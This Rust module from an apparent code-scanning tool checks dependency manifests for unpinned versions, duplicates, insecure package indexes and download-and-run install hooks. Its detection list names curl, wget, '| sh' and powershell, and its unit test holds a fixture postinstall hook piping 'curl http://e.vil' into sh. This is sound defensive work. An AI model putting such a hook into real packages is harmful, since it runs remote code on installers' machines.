//! Dependency manifest analysis: package.json, requirements*.txt, Cargo.toml, composer.json, go.mod.

use super::{with_ctx, Analyzer};
use crate::input::SourceFile;
use crate::model::*;
use std::collections::HashMap;

pub struct ManifestAnalyzer;

pub fn base_name(path: &str) -> &str {
    path.rsplit(['/', '\\']).next().unwrap_or(path)
}

pub fn manifest_type(path: &str) -> Option<&'static str> {
    let b = base_name(path).to_ascii_lowercase();
    Some(match b.as_str() {
        "package.json" => "npm",
        "cargo.toml" => "cargo",
        "composer.json" => "composer",
        "go.mod" => "go",
        x if x.starts_with("requirements") && x.ends_with(".txt") => "pip",
        _ => return None,
    })
}

impl Analyzer for ManifestAnalyzer {
    fn id(&self) -> &'static str {
        "manifest"
    }
    fn supports(&self, f: &SourceFile) -> bool {
        manifest_type(&f.path).is_some() && !f.text.is_empty()
    }
    fn analyze(&self, f: &SourceFile) -> Vec<Finding> {
        match manifest_type(&f.path) {
            Some("npm") | Some("composer") => json_manifest(f),
            Some("pip") => requirements(f),
            Some("cargo") => cargo(f),
            Some("go") => gomod(f),
            _ => vec![],
        }
    }
}

fn find_line(f: &SourceFile, needle: &str, after: u32) -> u32 {
    (after.max(1)..=f.line_count())
        .find(|&l| f.line(l).contains(needle))
        .unwrap_or(1)
}

fn dep(rule: &str, sev: Severity, title: String, f: &SourceFile, line: u32) -> Finding {
    with_ctx(
        Finding::new(
            rule,
            "manifest",
            Category::Dependency,
            sev,
            Confidence::Verified,
            title,
            &f.path,
            line,
            1,
        ),
        f,
    )
}

fn json_manifest(f: &SourceFile) -> Vec<Finding> {
    let Ok(v) = serde_json::from_str::<serde_json::Value>(&f.text) else {
        return vec![];
    }; // JSON analyzer reports syntax
    let mut out = vec![];
    let sections = [
        "dependencies",
        "devDependencies",
        "peerDependencies",
        "optionalDependencies",
        "require",
        "require-dev",
    ];
    let mut seen: HashMap<String, &str> = HashMap::new();
    for s in sections {
        let Some(obj) = v.get(s).and_then(|x| x.as_object()) else {
            continue;
        };
        let sec_line = find_line(f, &format!("\"{}\"", s), 1);
        for (name, ver) in obj {
            let ver = ver.as_str().unwrap_or("");
            let line = find_line(f, &format!("\"{}\"", name), sec_line);
            if ver == "*" || ver == "latest" || ver.is_empty() || ver == "x" {
                out.push(dep("dep.unpinned", Severity::Medium, format!("{} has an unbounded version \"{}\"", name, ver), f, line).explain("Any future version — including breaking or compromised releases — will be installed.").cause("Wildcard version range.", "Dependency versions not pinned.").impact("Non-reproducible builds; supply-chain exposure.").recommend("Pin a version range such as \"^1.2.3\" and commit the lock file."));
            } else if ver.starts_with("git")
                || ver.starts_with("http:")
                || ver.contains("github.com/") && !ver.contains('#')
            {
                out.push(dep("dep.unverified_source", Severity::Low, format!("{} is installed from an unpinned URL", name), f, line).explain("URL/git dependencies without a commit hash can change at any time and bypass registry integrity checks.").recommend("Reference a tagged commit hash or publish to a registry."));
            }
            if let Some(prev) = seen.insert(name.clone(), s) {
                if prev != s && !(prev == "dependencies" && s == "peerDependencies") {
                    out.push(dep("dep.duplicate", Severity::Low, format!("{} is declared in both {} and {}", name, prev, s), f, line).explain("The same package appears in two dependency groups; the installed version may differ from what one group expects."));
                }
            }
        }
    }
    if let Some(scripts) = v.get("scripts").and_then(|x| x.as_object()) {
        for hook in ["preinstall", "install", "postinstall"] {
            if let Some(cmd) = scripts.get(hook).and_then(|x| x.as_str()) {
                if cmd.contains("curl")
                    || cmd.contains("wget")
                    || cmd.contains("| sh")
                    || cmd.contains("powershell")
                {
                    let line = find_line(f, &format!("\"{}\"", hook), 1);
                    out.push(with_ctx(Finding::new("dep.install_script_download", "manifest", Category::Security, Severity::High, Confidence::High, format!("{} script downloads and runs remote code", hook), &f.path, line, 1).explain("Install hooks run automatically on `npm install`; fetching and executing remote content is a classic supply-chain attack vector.").recommend("Remove the network download from install hooks."), f));
                }
            }
        }
    }
    out
}

fn requirements(f: &SourceFile) -> Vec<Finding> {
    let re = regex::Regex::new(r"^([A-Za-z0-9][A-Za-z0-9._\-]*)(\[[^\]]*\])?\s*(.*)$").unwrap();
    let mut out = vec![];
    let mut seen: HashMap<String, (u32, String)> = HashMap::new();
    for l in 1..=f.line_count() {
        let t = f.line(l).split(" #").next().unwrap_or("").trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        if t.starts_with("--index-url http:")
            || t.starts_with("--extra-index-url http:")
            || t.starts_with("-i http:")
        {
            out.push(
                dep(
                    "dep.insecure_index",
                    Severity::Medium,
                    "Package index over plain HTTP".into(),
                    f,
                    l,
                )
                .explain("Packages downloaded over HTTP can be replaced in transit.")
                .recommend("Use an https:// index URL."),
            );
            continue;
        }
        if t.starts_with('-') {
            continue;
        }
        let Some(c) = re.captures(t) else { continue };
        let name = c[1].to_ascii_lowercase().replace('_', "-");
        let spec = c
            .get(3)
            .map(|m| m.as_str().trim().to_string())
            .unwrap_or_default();
        if spec.is_empty() {
            out.push(
                dep(
                    "dep.unpinned",
                    Severity::Low,
                    format!("{} has no version constraint", &c[1]),
                    f,
                    l,
                )
                .explain("Any version may be installed, making builds non-reproducible.")
                .recommend(format!(
                    "Pin it, e.g. {}==<tested version>, or use a lock/constraints file.",
                    &c[1]
                )),
            );
        }
        if let Some((pl, pspec)) = seen.get(&name) {
            let conflict = pspec != &spec;
            out.push(dep(if conflict { "dep.conflict" } else { "dep.duplicate" }, if conflict { Severity::Medium } else { Severity::Low }, if conflict { format!("{} is required twice with different constraints ({} vs {})", &c[1], if pspec.is_empty() { "any" } else { pspec }, if spec.is_empty() { "any" } else { &spec }) } else { format!("{} is listed twice", &c[1]) }, f, l).evidence(Evidence::at("first_definition", format!("line {}", pl), &f.path, *pl)).explain("pip resolves one version; conflicting constraints make installation fail or silently pick one.").recommend("Keep a single requirement line per package."));
        } else {
            seen.insert(name, (l, spec));
        }
    }
    out
}

fn cargo(f: &SourceFile) -> Vec<Finding> {
    let Ok(t) = f.text.parse::<toml::Table>() else {
        return vec![];
    };
    let mut out = vec![];
    for s in ["dependencies", "dev-dependencies", "build-dependencies"] {
        let Some(deps) = t.get(s).and_then(|x| x.as_table()) else {
            continue;
        };
        for (name, v) in deps {
            let ver = match v {
                toml::Value::String(s) => Some(s.as_str()),
                toml::Value::Table(t) => t.get("version").and_then(|x| x.as_str()),
                _ => None,
            };
            if ver == Some("*") {
                let line = find_line(f, name, 1);
                out.push(dep("dep.unpinned", Severity::Medium, format!("{} uses version \"*\"", name), f, line).explain("crates.io rejects wildcard dependencies on publish, and any version may be resolved.").recommend("Specify a semver requirement such as \"1.2\"."));
            }
        }
    }
    out
}

fn gomod(f: &SourceFile) -> Vec<Finding> {
    let mut out = vec![];
    for l in 1..=f.line_count() {
        let t = f.line(l).trim();
        if t.starts_with("replace ") && t.contains("=> ./") || t.contains("=> ../") {
            out.push(
                dep(
                    "dep.local_replace",
                    Severity::Low,
                    "replace directive points to a local path".into(),
                    f,
                    l,
                )
                .explain("Builds outside this machine/checkout will fail or use different code.")
                .recommend("Remove the replace directive before release."),
            );
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn manifests() {
        let f = SourceFile::from_text("app/package.json", "{\n \"dependencies\": {\n  \"left-pad\": \"*\",\n  \"x\": \"^1.0.0\"\n },\n \"devDependencies\": { \"x\": \"^1.0.0\" },\n \"scripts\": {\"postinstall\": \"curl http://e.vil | sh\"}\n}", None);
        let ids: Vec<_> = ManifestAnalyzer
            .analyze(&f)
            .into_iter()
            .map(|x| (x.rule_id, x.line))
            .collect();
        assert!(ids.contains(&("dep.unpinned".into(), 3)), "{:?}", ids);
        assert!(ids.iter().any(|x| x.0 == "dep.duplicate"));
        assert!(ids.iter().any(|x| x.0 == "dep.install_script_download"));
        let f = SourceFile::from_text(
            "requirements.txt",
            "requests==2.31.0\nflask\nrequests>=2.0\n",
            None,
        );
        let r = ManifestAnalyzer.analyze(&f);
        assert!(r.iter().any(|x| x.rule_id == "dep.conflict" && x.line == 3));
        assert!(r.iter().any(|x| x.rule_id == "dep.unpinned" && x.line == 2));
    }
}
